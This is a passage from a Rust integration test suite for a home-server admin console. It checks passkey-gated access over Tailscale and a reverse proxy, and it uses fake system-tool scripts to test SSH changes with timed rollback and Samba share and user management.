        r.push_str(&format!("Tailscale-User-Login: {l}\r\n"));
    }
    r.push_str(extra);
    r.push_str("\r\n");
    r.push_str(body);
    r
}

fn ts(sock: &Path, request: &str) -> (u16, String, String) {
    let s = UnixStream::connect(sock).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    exchange(s, request)
}

fn ts_post(
    sock: &Path,
    path: &str,
    from: &str,
    cookie: Option<&str>,
    csrf: Option<&str>,
    body: &Value,
) -> (u16, String, Value) {
    let mut extra = format!("Origin: https://{TS_HOST}\r\nSec-Fetch-Site: same-origin\r\nContent-Type: application/json\r\n");
    if let Some(c) = cookie {
        extra.push_str(&format!("Cookie: __Host-haseen-console={c}\r\n"));
    }
    if let Some(t) = csrf {
        extra.push_str(&format!("X-CSRF-Token: {t}\r\n"));
    }
    let (c, head, body) = ts(
        sock,
        &ts_request(
            "POST",
            path,
            from,
            Some("owner@github"),
            &extra,
            &body.to_string(),
        ),
    );
    (c, head, serde_json::from_str(&body).unwrap_or(Value::Null))
}

#[test]
fn the_tailscale_door_reads_for_the_owner_and_writes_with_a_passkey() {
    let dir = scratch("tsdoor");
    let (_h, sock) = helper_with(&dir, Some(uid()), true);
    let (_w, addr, ts_sock, _pg) = web_with_doors(&dir, &sock, uid());
    let port = addr.rsplit(':').next().unwrap();
    let local = format!("localhost:{port}");
    let phone_here = passkey::Key::new(7, &format!("http://{local}"));
    let phone_ts = passkey::Key::new(21, &format!("https://{TS_HOST}"));
    let other = tip(2, 2);

    // Claimed on this machine first.
    let code = console::client::call(&sock, "claim.begin", json!({})).unwrap()["code"]
        .as_str()
        .unwrap()
        .to_string();
    let (_, _, begin) = post(
        &addr,
        &local,
        "/api/enroll/begin",
        None,
        None,
        &json!({ "code": code, "label": "Phone" }),
    );
    let ch = begin["publicKey"]["challenge"]
        .as_str()
        .unwrap()
        .to_string();
    let (c, _, _) = post(
        &addr,
        &local,
        "/api/enroll/finish",
        None,
        None,
        &json!({ "ceremony": begin["ceremony"], "credential": phone_here.create(&ch), "code": code, "label": "Phone" }),
    );
    assert_eq!(c, 200);

    // Tailscale vouches for the owner on another device: the console reads.
    let (c, head, page) = ts(
        &ts_sock,
        &ts_request("GET", "/", &other, Some("owner@github"), "", ""),
    );
    assert_eq!(c, 200, "{head}");
    assert!(
        page.contains("<h1>Overview</h1>") && page.contains("Read-only over Tailscale"),
        "{page}"
    );
    assert!(page.contains(TS_HOST), "the open door is listed");
    let (c, _, page) = ts(
        &ts_sock,
        &ts_request("GET", "/security", &other, Some("owner@github"), "", ""),
    );
    assert_eq!(c, 200);
    assert!(
        !page.contains("remove-passkey") && !page.contains("logout-all"),
        "nothing changes from a read-only page"
    );

    // Anyone or anything else is refused, before any page or file.
    let me = tip(1, 1);
    for (why, req) in [
        (
            "this machine itself",
            ts_request("GET", "/", &me, Some("owner@github"), "", ""),
        ),
        (
            "another user",
            ts_request("GET", "/", &other, Some("guest@github"), "", ""),
        ),
        (
            "a tagged node",
            ts_request("GET", "/", &other, None, "", ""),
        ),
        (
            "funnel",
            ts_request(
                "GET",
                "/",
                &other,
                Some("owner@github"),
                "Tailscale-Funnel-Request: ?1\r\n",
                "",
            ),
        ),
        (
            "off the tailnet",
            ts_request(
                "GET",
                "/app.js",
                "203.0.113.9",
                Some("owner@github"),
                "",
                "",
            ),
        ),
    ] {
        let (c, _, body) = ts(&ts_sock, &req);
        assert_eq!(c, 403, "{why}: {body}");
    }

    // A write needs a passkey made for this door's name.
    let (c, _, r) = ts_post(&ts_sock, "/api/login/begin", &other, None, None, &json!({}));
    assert_eq!(c, 409, "no passkey for this name yet: {r}");
    let (c, _, page) = ts(
        &ts_sock,
        &ts_request("GET", "/signin", &other, Some("owner@github"), "", ""),
    );
    assert_eq!(c, 200);
    assert!(
        page.contains("No passkey for box.tail0.ts.net yet"),
        "{page}"
    );
    // The localhost passkey does not count here.
    // A code for the loopback door does nothing here.
    let loop_code = console::client::call(&sock, "claim.begin", json!({})).unwrap()["code"]
        .as_str()
        .unwrap()
        .to_string();
    let (c, _, r) = ts_post(
        &ts_sock,
        "/api/enroll/begin",
        &other,
        None,
        None,
        &json!({ "code": loop_code, "label": "x" }),
    );
    assert_eq!(c, 400, "{r}");
    let err = console::client::call(
        &sock,
        "claim.begin",
        json!({ "reset": true, "door": "tailscale" }),
    )
    .unwrap_err();
    assert!(err.contains("this machine only"), "{err}");
    let code = console::client::call(&sock, "claim.begin", json!({ "door": "tailscale" })).unwrap();
    assert_eq!(code["mode"], "add");
    let code = code["code"].as_str().unwrap().to_string();
    let (c, _, begin) = ts_post(
        &ts_sock,
        "/api/enroll/begin",
        &other,
        None,
        None,
        &json!({ "code": code, "label": "Phone over Tailscale" }),
    );
    assert_eq!(c, 200, "{begin}");
    assert_eq!(begin["publicKey"]["rp"]["id"], "box.tail0.ts.net");
    let ch = begin["publicKey"]["challenge"]
        .as_str()
        .unwrap()
        .to_string();
    // A passkey answer made for localhost is not this door's.
    let (c, _, _) = ts_post(
        &ts_sock,
        "/api/enroll/finish",
        &other,
        None,
        None,
        &json!({ "ceremony": begin["ceremony"], "credential": phone_here.create(&ch), "code": code, "label": "x" }),
    );
    assert_eq!(c, 400);
    let (_, _, begin) = ts_post(
        &ts_sock,
        "/api/enroll/begin",
        &other,
        None,
        None,
        &json!({ "code": code, "label": "Phone over Tailscale" }),
    );
    let ch = begin["publicKey"]["challenge"]
        .as_str()
        .unwrap()
        .to_string();
    let (c, head, r) = ts_post(
        &ts_sock,
        "/api/enroll/finish",
        &other,
        None,
        None,
        &json!({ "ceremony": begin["ceremony"], "credential": phone_ts.create(&ch), "code": code, "label": "Phone over Tailscale" }),
    );
    assert_eq!(c, 200, "{r}");
    let line = head
        .lines()
        .find(|l| {
            l.to_ascii_lowercase()
                .starts_with("set-cookie: __host-haseen-console=")
        })
        .expect("a __Host- cookie");
    assert!(
        line.contains("Secure") && line.contains("HttpOnly") && line.contains("SameSite=Strict"),
        "{line}"
    );
    let cookie = line
        .split_once('=')
        .unwrap()
        .1
        .split(';')
        .next()
        .unwrap()
        .to_string();
    let extra = format!("Cookie: __Host-haseen-console={cookie}\r\n");
    let (c, _, page) = ts(
        &ts_sock,
        &ts_request("GET", "/security", &other, Some("owner@github"), &extra, ""),
    );
    assert_eq!(c, 200);
    assert!(
        page.contains("logout-all") && !page.contains("Read-only over Tailscale"),
        "signed in"
    );
    // The session is this door's alone, and still needs Tailscale's word.
    let (c, _, _) = ts(
        &ts_sock,
        &ts_request("GET", "/security", &other, Some("guest@github"), &extra, ""),
    );
    assert_eq!(c, 403);
    assert_eq!(get_with_cookie(&addr, &local, "/security", &cookie).0, 303);

    let log = std::fs::read_to_string(dir.join("state/audit.jsonl")).unwrap();
    assert!(log.contains("\"detail\":\"tailscale\""), "{log}");
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn the_tailscale_socket_answers_tailscaled_only() {
    let dir = scratch("tspeer");
    let (_h, sock) = helper_with(&dir, Some(uid()), true);
    let (_w, _addr, ts_sock, _pg) = web_with_doors(&dir, &sock, uid() + 1);
    let (c, _, _) = ts(
        &ts_sock,
        &ts_request("GET", "/healthz", &tip(2, 2), Some("owner@github"), "", ""),
    );
    assert_eq!(c, 0, "the connection is closed unanswered");
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn the_drivetek_connect_door_always_asks_for_a_passkey() {
    let dir = scratch("pgdoor");
    let (_h, sock) = helper_with(&dir, Some(uid()), true);
    let (_w, _addr, _ts, dc) = web_with_doors(&dir, &sock, uid());
    let code =
        console::client::call(&sock, "claim.begin", json!({ "door": "drivetek-connect" })).unwrap();
    assert_eq!(code["mode"], "claim");
    let req = |extra: &str| {
        let s = TcpStream::connect(&dc).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        exchange(s, &format!("GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-Host: {DC_HOST}\r\nX-Forwarded-Proto: https\r\nConnection: close\r\n{extra}\r\n"))
    };
    let (c, _, page) = req("Remote-User-Id: u_owner\r\nX-Forwarded-For: 10.90.128.7\r\n");
    assert_eq!(c, 200);
    assert!(page.contains("Claim this machine"), "{page}");
    for (why, extra) in [
        ("no user", "X-Forwarded-For: 10.90.128.7\r\n"),
        (
            "another user",
            "Remote-User-Id: u_guest\r\nX-Forwarded-For: 10.90.128.7\r\n",
        ),
        (
            "outside the overlay",
            "Remote-User-Id: u_owner\r\nX-Forwarded-For: 10.91.0.1\r\n",
        ),
    ] {
        assert_eq!(req(extra).0, 403, "{why}");
    }
    // The claim works through this door too, with a passkey for its name
    // and a __Host- cookie.
    let key = passkey::Key::new(5, &format!("https://{DC_HOST}"));
    let code = code["code"].as_str().unwrap().to_string();
    let dc_post = |path: &str, body: &Value| {
        let body = body.to_string();
        let s = TcpStream::connect(&dc).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        let (c, head, b) = exchange(s, &format!("POST {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Forwarded-Host: {DC_HOST}\r\nX-Forwarded-Proto: https\r\nRemote-User-Id: u_owner\r\nX-Forwarded-For: 10.90.128.7\r\nOrigin: https://{DC_HOST}\r\nSec-Fetch-Site: same-origin\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len()));
        (
            c,
            head,
            serde_json::from_str::<Value>(&b).unwrap_or(Value::Null),
        )
    };
    let (c, _, begin) = dc_post(
        "/api/enroll/begin",
        &json!({ "code": code, "label": "Phone" }),
    );
    assert_eq!(c, 200, "{begin}");
    assert_eq!(begin["publicKey"]["rp"]["id"], DC_HOST);
    let ch = begin["publicKey"]["challenge"]
        .as_str()
        .unwrap()
        .to_string();
    let (c, head, r) = dc_post(
        "/api/enroll/finish",
        &json!({ "ceremony": begin["ceremony"], "credential": key.create(&ch), "code": code, "label": "Phone" }),
    );
    assert_eq!(c, 200, "{r}");
    assert!(head.contains("__Host-haseen-console=") && head.contains("Secure"));
    // Signed out, a Drivetek Connect visit is the sign-in page: no read-only view.
    let (c, _, page) = req("Remote-User-Id: u_owner\r\nX-Forwarded-For: 10.90.128.7\r\n");
    assert_eq!(c, 200);
    assert!(
        page.contains("Sign in with a passkey") && !page.contains("Overview"),
        "{page}"
    );
    let log = std::fs::read_to_string(dir.join("state/audit.jsonl")).unwrap();
    assert!(log.contains("\"detail\":\"drivetek-connect\""), "{log}");
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn a_door_socket_needs_its_settings() {
    let dir = scratch("nodoorenv");
    let out = Command::new(env!("CARGO_BIN_EXE_haseen-console"))
        .args(["--listen", "127.0.0.1:0", "--tailscale-socket"])
        .arg(dir.join("t.sock"))
        .env_remove("HASEEN_CONSOLE_TAILSCALE_HOST")
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("without HASEEN_CONSOLE_TAILSCALE_"));
    std::fs::remove_dir_all(&dir).unwrap();
}

// --- plan 276: SSH, through the change pipeline -----------------------------

/// Stand-ins for the tools the helper runs, keeping their state in ROOT:
/// systemctl (units as files), sshd (-t refuses port 666; -T reads the
/// drop-in and prints OpenSSH 10's capitalized keys, and a second Port when
/// 00-other.conf exists), systemd-run (records the rollback), ssh-keygen
/// (fingerprints what comes on its input) and tailscale.
fn fake_tools(root: &Path) -> PathBuf {
    let bin = root.join("fakebin");
    std::fs::create_dir_all(&bin).unwrap();
    std::fs::create_dir_all(root.join("units")).unwrap();
    std::fs::create_dir_all(root.join("etc/ssh/sshd_config.d")).unwrap();
    let r = root.display();
    let script = |name: &str, body: String| {
        let p = bin.join(name);
        std::fs::write(
            &p,
            format!("#!/bin/sh\necho \"{name} $*\" >>'{r}/calls.log'\n{body}"),
        )
        .unwrap();
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
    };
    script(
        "systemctl",
        format!(
            r#"u='{r}/units'
c=$1; shift
[ "$1" = --no-block ] && shift
now=; [ "$1" = --now ] && {{ now=1; shift; }}
case "$c" in
is-enabled) [ -e "$u/$1.enabled" ] && echo enabled || echo disabled ;;
is-active) [ -e "$u/$1.active" ] && echo active || echo inactive ;;
enable) [ -e "$u/$1.enable-fails" ] && {{ echo "Failed to enable $1" >&2; exit 1; }}; touch "$u/$1.enabled"; [ -n "$now" ] && touch "$u/$1.active" ;;
disable) rm -f "$u/$1.enabled"; [ -n "$now" ] && rm -f "$u/$1.active" ;;
reload) [ -e "$u/$1.reload-fails" ] && {{ echo 'Job failed' >&2; exit 1; }} ;;
start|restart|reload-or-restart) touch "$u/$1.active" ;;
stop) for x in "$@"; do rm -f "$u/$x.active"; done ;;
show) for a; do last=$a; done
    case "$last" in
    *missing*) echo LoadState=not-found ;;
    other-name.service) printf 'LoadState=loaded\nId=sshd.service\nNames=sshd.service other-name.service\n' ;;
    *) printf 'LoadState=loaded\nId=%s\nNames=%s\n' "$last" "$last" ;;
    esac ;;
list-unit-files) printf 'caddy.service enabled\nsshd.service enabled\nfoo@.service static\n' ;;
esac
exit 0
"#
        ),
    );
    script(
        "sshd",
        format!(
            r#"d='{r}/etc/ssh/sshd_config.d/01-haseen.conf'
case "$1" in
-t) if grep -q '^Port 666$' "$d" 2>/dev/null; then echo 'Bad port 666' >&2; exit 1; fi ;;
-T) p=$(sed -n 's/^Port //p' "$d" 2>/dev/null); echo "Port ${{p:-22}}"
    [ -e '{r}/etc/ssh/sshd_config.d/00-other.conf' ] && echo 'Port 2200'
    grep -q '^PasswordAuthentication yes' "$d" 2>/dev/null && echo 'PasswordAuthentication yes' || echo 'PasswordAuthentication no'
    grep -q '^KbdInteractiveAuthentication yes' "$d" 2>/dev/null && echo 'KbdInteractiveAuthentication yes' || echo 'KbdInteractiveAuthentication no'
    r=$(sed -n 's/^PermitRootLogin //p' "$d" 2>/dev/null); echo "PermitRootLogin ${{r:-no}}" ;;
esac
exit 0
"#
        ),
    );
    // `--pipe` runs the program after `--` (Samba's tools, plan 277); the
    // rollback timer's run is only recorded.
    // newt's download (plan 289): systemd writes curl's output into the
    // file StandardOutput names; here a stand-in newt, or other bytes.
    script(
        "systemd-run",
        format!(
            r#"case " $* " in *' --pipe '*) while [ "$1" != -- ]; do shift; done; shift; exec "$@" ;; esac
for a; do case "$a" in --property=StandardOutput=truncate:*)
    [ -e '{r}/fetch-fails' ] && exit 1
    if [ -e '{r}/fetch-other' ]; then echo 'not newt' >"${{a#--property=StandardOutput=truncate:}}"; else echo 'fake newt' >"${{a#--property=StandardOutput=truncate:}}"; fi ;;
esac; done
exit 0
"#
        ),
    );
    script("smbd", String::from("exit 0\n"));
    // pacman -Qo: the package that owns a path.
    script(
        "pacman",
        String::from("[ \"$1\" = -Qo ] && echo \"$2 is owned by claude-code 2.1.341-1\"\n"),
    );
    // curl --config -: the key must come on its input, never in an argument.
    script(
        "curl",
        format!(
            r#"cfg=$(cat); printf '%s\n' "$cfg" >'{r}/curl-config'
case "$cfg" in *'Bearer sk-good-key'*) printf '{{"data":[{{"id":"claude-opus"}},{{"id":"gpt-5"}}]}}' ;; *) echo 'curl: (22) The requested URL returned error: 401' >&2; exit 22 ;; esac
"#
        ),
    );
    // testparm loads smb.conf and the file it includes; a share on
    // /srv/refused is a configuration it refuses.
    script(
        "testparm",
        format!(
            r#"conf=$3
inc=$(sed -n 's/^include = //p' "$conf")
f="{r}$inc"
if [ -n "$inc" ] && grep -q 'path = /srv/refused' "$f" 2>/dev/null; then echo 'Error loading services.' >&2; exit 1; fi
grep -q bogus "$conf" && echo 'Unknown parameter encountered: "bogus"' >&2
echo 'Loaded services file OK.' >&2
grep -q 'hide-include' "$conf" && inc=
printf '[global]\n\tmap to guest = never\n'
grep '^\[' "$conf" | grep -vi '^\[global\]'
[ -n "$inc" ] && grep '^\[' "$f"
exit 0
"#
        ),
    );
    // Samba's accounts, one `name:flags` line each in smbusers.
    script(
        "pdbedit",
        format!(
            r#"[ -e '{r}/smbusers' ] || exit 0
while IFS=: read -r n fl; do printf 'Unix username:        %s\nAccount Flags:        [%sU          ]\n---------------\n' "$n" "$fl"; done <'{r}/smbusers'
"#
        ),
    );
    script(
        "smbpasswd",
        format!(
            r#"u='{r}/smbusers'; touch "$u"
case "$1" in
-a) read -r a; read -r b; [ "$a" = "$b" ] || exit 1; printf '%s\n' "$a" >>'{r}/pw.log'
    grep -q "^$3:" "$u" || echo "$3:" >>"$u" ;;
-x) grep -v "^$2:" "$u" >"$u.n"; mv "$u.n" "$u" ;;
-d) sed -i "s/^$2:.*/$2:D/" "$u" ;;
-e) sed -i "s/^$2:.*/$2:/" "$u" ;;
esac
"#
        ),
    );
    // `-l -f -`: one fingerprint for each key line on its input.
    script(
        "ssh-keygen",
        String::from("[ \"$3\" = - ] || exit 1\nwhile read -r t k c; do echo \"256 SHA256:fp-$c $c (ED25519)\"; done\n"),
    );
    script("tailscale", String::from("echo '{\"RunSSH\": false}'\n"));
    bin
}

fn helper_on_tree(dir: &Path, root: &Path, bin: &Path) -> (Kill, PathBuf) {
    let sock = dir.join("helper.sock");
    let child = Command::new(env!("CARGO_BIN_EXE_haseen-console-helper"))
        .arg("--socket")
        .arg(&sock)
        .arg("--state-dir")
        .arg(dir.join("state"))
        .arg("--config-dir")
        .arg(dir.join("etc"))
        .arg("--allow-uid")
        .arg(uid().to_string())
        .arg("--root")
        .arg(root)
        .arg("--bin-dir")
        .arg(bin)
        .spawn()
        .unwrap();
    let start = Instant::now();
    while UnixStream::connect(&sock).is_err() {
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "helper did not start"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    (Kill(child), sock)
}

fn want(running: bool, port: u16, passwords: bool) -> Value {
    json!({ "running": running, "at_boot": true, "port": port, "passwords": passwords, "root_login": "no" })
}

#[test]
fn ssh_changes_roll_back_unless_kept() {
    let dir = scratch("ssh");
    let root = dir.join("root");
    let bin = fake_tools(&root);
    std::fs::write(root.join("units/sshd.service.enabled"), "").unwrap();
    std::fs::write(root.join("units/sshd.service.active"), "").unwrap();
    std::fs::write(root.join("etc/ssh/ssh_host_ed25519_key"), "").unwrap();
    std::fs::create_dir_all(root.join("home/owner/.ssh")).unwrap();
    // Another account's keys, which a link must not pass off as mallory's.
    std::fs::create_dir_all(root.join("home/mallory")).unwrap();
    std::os::unix::fs::symlink(root.join("home/owner/.ssh"), root.join("home/mallory/.ssh"))
        .unwrap();
    std::fs::write(
        root.join("home/owner/.ssh/authorized_keys"),
        "ssh-ed25519 AAAA phone\nssh-ed25519 BBBB laptop\n",
    )
    .unwrap();
    let (_h, sock) = helper_on_tree(&dir, &root, &bin);
    let dropin = root.join("etc/ssh/sshd_config.d/01-haseen.conf");
    let calls = || std::fs::read_to_string(root.join("calls.log")).unwrap_or_default();

    let st = console::client::call(&sock, "ssh.status", json!({})).unwrap();
    assert_eq!(st["installed"], true);
    assert_eq!(
        (st["running"].clone(), st["at_boot"].clone()),
        (json!(true), json!(true))
    );
    assert_eq!(st["port"], 22, "OpenSSH 10's capitalized keys are read");
    assert_eq!(st["passwords"], false);
    assert_eq!(
        st["keys"],
        json!([
            { "user": "mallory", "keys": [], "error": "~/.ssh is a link or not a folder: left out" },
            { "user": "owner", "keys": ["256 SHA256:fp-phone phone (ED25519)", "256 SHA256:fp-laptop laptop (ED25519)"] },
        ]),
        "the helper reads the file, follows no link, and hands it to ssh-keygen on its input"
    );
    // A big key file does not freeze the helper (re-check, finding 1).
    let big: String = (0..3000)
        .map(|i| format!("ssh-ed25519 AAAA key-{i}-{}\n", "x".repeat(60)))
        .collect();
    std::fs::write(root.join("home/owner/.ssh/authorized_keys"), &big).unwrap();
    let start = Instant::now();
    let st = console::client::call(&sock, "ssh.status", json!({})).unwrap();
    assert!(
        start.elapsed() < Duration::from_secs(10),
        "took {:?}",
        start.elapsed()
    );
    assert_eq!(
        st["keys"][1]["keys"].as_array().unwrap().len(),
        64,
        "at most 64 shown"
    );
    std::fs::write(
        root.join("home/owner/.ssh/authorized_keys"),
        "ssh-ed25519 AAAA phone\n",
    )
    .unwrap();

    // Off, and not kept: the rollback puts it back.
    let r = console::client::call(&sock, "ssh.set", want(false, 22, false)).unwrap();
    assert_eq!(r["changed"], true);
    assert_eq!(r["summary"], "SSH stopped");
    let id = r["id"].as_str().unwrap().to_string();
    assert!(
        calls().contains(&format!(
            "systemd-run --unit=haseen-console-undo-{id} --on-active=120"
        )),
        "{}",
        calls()
    );
    assert!(!root.join("units/sshd.service.active").exists(), "stopped");
    assert!(!dropin.exists(), "turning SSH off touches no file");
    let status = console::client::call(&sock, "status", json!({})).unwrap();
    assert_eq!(status["pending"]["id"], id.as_str());
    let err = console::client::call(&sock, "ssh.set", want(true, 22, false)).unwrap_err();
    assert!(
        err.contains("waiting for its confirmation"),
        "one change at a time: {err}"
    );
    // The timer fires: the helper again, as systemd-run would run it.
    let out = Command::new(env!("CARGO_BIN_EXE_haseen-console-helper"))
        .args(["--undo", &id, "--state-dir"])
        .arg(dir.join("state"))
        .arg("--root")
        .arg(&root)
        .arg("--bin-dir")
        .arg(&bin)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        root.join("units/sshd.service.active").exists(),
        "running again"
    );
    assert_eq!(
        console::client::call(&sock, "status", json!({})).unwrap()["pending"],
        Value::Null
    );

    // A new port, kept: the drop-in, with haseen setup sshd's lines.
    let r = console::client::call(&sock, "ssh.set", want(true, 222, false)).unwrap();
    let id = r["id"].as_str().unwrap().to_string();
    assert_eq!(
        std::fs::read_to_string(&dropin).unwrap(),
        "# Written by `haseen setup sshd`.\nPort 222\nPermitRootLogin no\nPasswordAuthentication no\nKbdInteractiveAuthentication no\n"
    );
    assert!(calls().contains("systemctl reload-or-restart sshd.service"));
    console::client::call(&sock, "change.confirm", json!({ "id": id })).unwrap();
    assert!(calls().contains(&format!("systemctl stop haseen-console-undo-{id}.timer")));
    assert_eq!(
        console::client::call(&sock, "ssh.status", json!({})).unwrap()["port"],
        222
    );
    let r = console::client::call(&sock, "ssh.set", want(true, 222, false)).unwrap();
    assert_eq!(r["changed"], false, "nothing to change");

    // sshd refuses: nothing changes, nothing is armed.
    let armed = calls().matches("systemd-run").count();
    let err = console::client::call(&sock, "ssh.set", want(true, 666, false)).unwrap_err();
    assert!(
        err.contains("sshd refused the settings") && err.contains("Bad port 666"),
        "{err}"
    );
    assert!(
        std::fs::read_to_string(&dropin)
            .unwrap()
            .contains("Port 222\n"),
        "put back at once"
    );
    assert_eq!(calls().matches("systemd-run").count(), armed);

    // A port above 1024 is anyone's while sshd is down: refused.
    let err = console::client::call(&sock, "ssh.set", want(true, 2222, false)).unwrap_err();
    assert!(err.contains("below 1024"), "{err}");

    // Another file adds a port: sshd -T says so, and nothing changes.
    std::fs::write(
        root.join("etc/ssh/sshd_config.d/00-other.conf"),
        "Port 2200\n",
    )
    .unwrap();
    let err = console::client::call(&sock, "ssh.set", want(true, 22, false)).unwrap_err();
    assert!(
        err.contains("another sshd setting overrides these"),
        "{err}"
    );
    assert!(
        std::fs::read_to_string(&dropin)
            .unwrap()
            .contains("Port 222\n"),
        "put back"
    );
    std::fs::remove_file(root.join("etc/ssh/sshd_config.d/00-other.conf")).unwrap();

    // Undone by hand.
    let r = console::client::call(&sock, "ssh.set", want(true, 222, true)).unwrap();
    let id = r["id"].as_str().unwrap().to_string();
    assert!(std::fs::read_to_string(&dropin)
        .unwrap()
        .contains("PasswordAuthentication yes"));
    // An id that is not one stops no timer (review finding 5).
    let before = calls().matches("systemctl stop").count();
    assert!(console::client::call(&sock, "change.revert", json!({ "id": "*" })).is_err());
    assert_eq!(calls().matches("systemctl stop").count(), before);
    console::client::call(&sock, "change.revert", json!({ "id": id })).unwrap();
    assert!(std::fs::read_to_string(&dropin)
        .unwrap()
        .contains("PasswordAuthentication no"));
    assert!(
        console::client::call(&sock, "change.confirm", json!({ "id": id })).is_err(),
        "gone"
    );

    // An undo the timer is running: it is shown, and nothing new starts
    // over it (re-check, findings 2 and 4).
    let r = console::client::call(&sock, "ssh.set", want(true, 222, true)).unwrap();
    let id = r["id"].as_str().unwrap().to_string();
    let pending = dir.join("state/pending");
    std::fs::rename(
        pending.join(format!("{id}.json")),
        pending.join(format!(".{id}.undoing")),
    )
    .unwrap();
    let st = console::client::call(&sock, "status", json!({})).unwrap();
    assert!(
        st["pending"]["summary"]
            .as_str()
            .unwrap()
            .starts_with("being undone"),
        "{st}"
    );
    let err = console::client::call(&sock, "ssh.set", want(true, 22, false)).unwrap_err();
    assert!(err.contains("waiting for its confirmation"), "{err}");
    // Its run is gone (the stand-in says no unit is active): Undo finishes it.
    console::client::call(&sock, "change.revert", json!({ "id": id })).unwrap();
    assert!(std::fs::read_to_string(&dropin)
        .unwrap()
        .contains("PasswordAuthentication no"));
    assert_eq!(
        console::client::call(&sock, "status", json!({})).unwrap()["pending"],
        Value::Null
    );

    // A restart in the two minutes: the boot's --recover undoes it.
    let r = console::client::call(&sock, "ssh.set", want(false, 222, false)).unwrap();
    assert_eq!(r["changed"], true);
    assert!(!root.join("units/sshd.service.active").exists());
    let out = Command::new(env!("CARGO_BIN_EXE_haseen-console-helper"))
        .args(["--recover", "--state-dir"])
        .arg(dir.join("state"))
        .arg("--root")
        .arg(&root)
        .arg("--bin-dir")
        .arg(&bin)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        root.join("units/sshd.service.active").exists(),
        "running again after the restart"
    );
    assert!(
        calls().contains("systemctl start --no-block sshd.service"),
        "queued, never waited for: sshd is ordered after the recovery"
    );
    assert_eq!(
        console::client::call(&sock, "status", json!({})).unwrap()["pending"],
        Value::Null
    );

    let log = std::fs::read_to_string(dir.join("state/audit.jsonl")).unwrap();
    for want in [
        "rolled back at boot",
        "\"ssh.set\"",
        "\"change.rollback\"",
        "rolled back, not confirmed in time: SSH stopped",
        "\"change.confirm\"",
        "\"change.revert\"",
    ] {
        assert!(log.contains(want), "{want} missing from {log}");
    }
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn samba_shares_and_users() {
    let dir = scratch("samba");
    let root = dir.join("root");
    let bin = fake_tools(&root);
    for d in ["etc/samba", "srv/media/films", "srv/refused", "outside"] {
        std::fs::create_dir_all(root.join(d)).unwrap();
    }
    std::os::unix::fs::symlink(root.join("outside"), root.join("srv/escape")).unwrap();
    std::fs::write(
        root.join("etc/passwd"),
        "root:x:0:0::/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n",
    )
    .unwrap();
    std::fs::write(
        root.join("etc/group"),
        "wheel:x:998:alice\nfamily:x:1001:alice\n",
    )
    .unwrap();
    let conf = root.join("etc/samba/smb.conf");
    std::fs::write(
        &conf,
        "[global]\n   workgroup = WORKGROUP\n   bogus = 1\n[home]\n   path = /home/alice\n",
    )
    .unwrap();
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&conf, std::fs::Permissions::from_mode(0o644)).unwrap();
    let shares = root.join("etc/samba/haseen-console-shares.conf");
    let (_h, sock) = helper_on_tree(&dir, &root, &bin);
    let call = |verb: &str, args: Value| console::client::call(&sock, verb, args);
    let calls = || std::fs::read_to_string(root.join("calls.log")).unwrap_or_default();
    let share = |name: &str, path: &str| {
        json!({ "name": name, "path": path, "read_only": false, "guest": false,
                "valid_users": ["alice", "@family"], "force_group": "family", "create_mask": "0664" })
    };

    let st = call("samba.status", json!({})).unwrap();
    assert_eq!(st["installed"], true);
    assert_eq!(st["shares"], json!([]));
    assert_eq!(
        st["others"],
        json!(["home"]),
        "smb.conf's own shares are listed"
    );
    assert!(
        st["check_error"].is_null(),
        "an unknown parameter is testparm's warning, not a refusal: {st}"
    );
    assert_eq!(st["users"], json!([]));
    assert_eq!(
        st["candidates"],
        json!(["alice"]),
        "people only, never root"
    );
    assert!(
        calls().contains("systemd-run --quiet --wait --pipe --collect"),
        "Samba's tools run in a unit of their own: {}",
        calls()
    );

    // Added: the file, the include line once, and no reload while smbd is off.
    let r = call("samba.share.set", share("media", "/srv/media")).unwrap();
    assert_eq!(r["changed"], true);
    assert_eq!(r["summary"], "share media added (/srv/media)");
    let text = std::fs::read_to_string(&shares).unwrap();
    assert!(
        text.contains("[media]\n   path = /srv/media\n   read only = no\n"),
        "{text}"
    );
    let c = std::fs::read_to_string(&conf).unwrap();
    assert!(
        c.starts_with("[global]\n   workgroup = WORKGROUP\n   bogus = 1\n[home]\n"),
        "the rest is kept"
    );
    assert_eq!(
        c.matches("include = /etc/samba/haseen-console-shares.conf")
            .count(),
        1
    );
    assert_eq!(
        std::fs::metadata(&conf).unwrap().permissions().mode() & 0o777,
        0o644,
        "smb.conf keeps its mode: users' tools read it"
    );
    assert!(!calls().contains("systemctl reload smb.service"));
    let st = call("samba.status", json!({})).unwrap();
    assert_eq!(st["shares"][0]["name"], "media");
    assert_eq!(st["shares"][0]["perms"]["exists"], true);
    assert_eq!(st["others"], json!(["home"]));

    // Changed while smbd runs: it reloads; the include line is not added twice.
    std::fs::write(root.join("units/smb.service.active"), "").unwrap();
    let mut changed = share("media", "/srv/media");
    changed["read_only"] = json!(true);
    let r = call("samba.share.set", changed.clone()).unwrap();
    assert_eq!(r["summary"], "share media changed (/srv/media)");
    assert!(calls().contains("systemctl reload smb.service"));
    let c = std::fs::read_to_string(&conf).unwrap();
    assert_eq!(c.matches("include = ").count(), 1);
    let r = call("samba.share.set", changed).unwrap();
    assert_eq!(r["changed"], false, "the same share changes nothing");

    // Refused before anything is written, or put back after testparm.
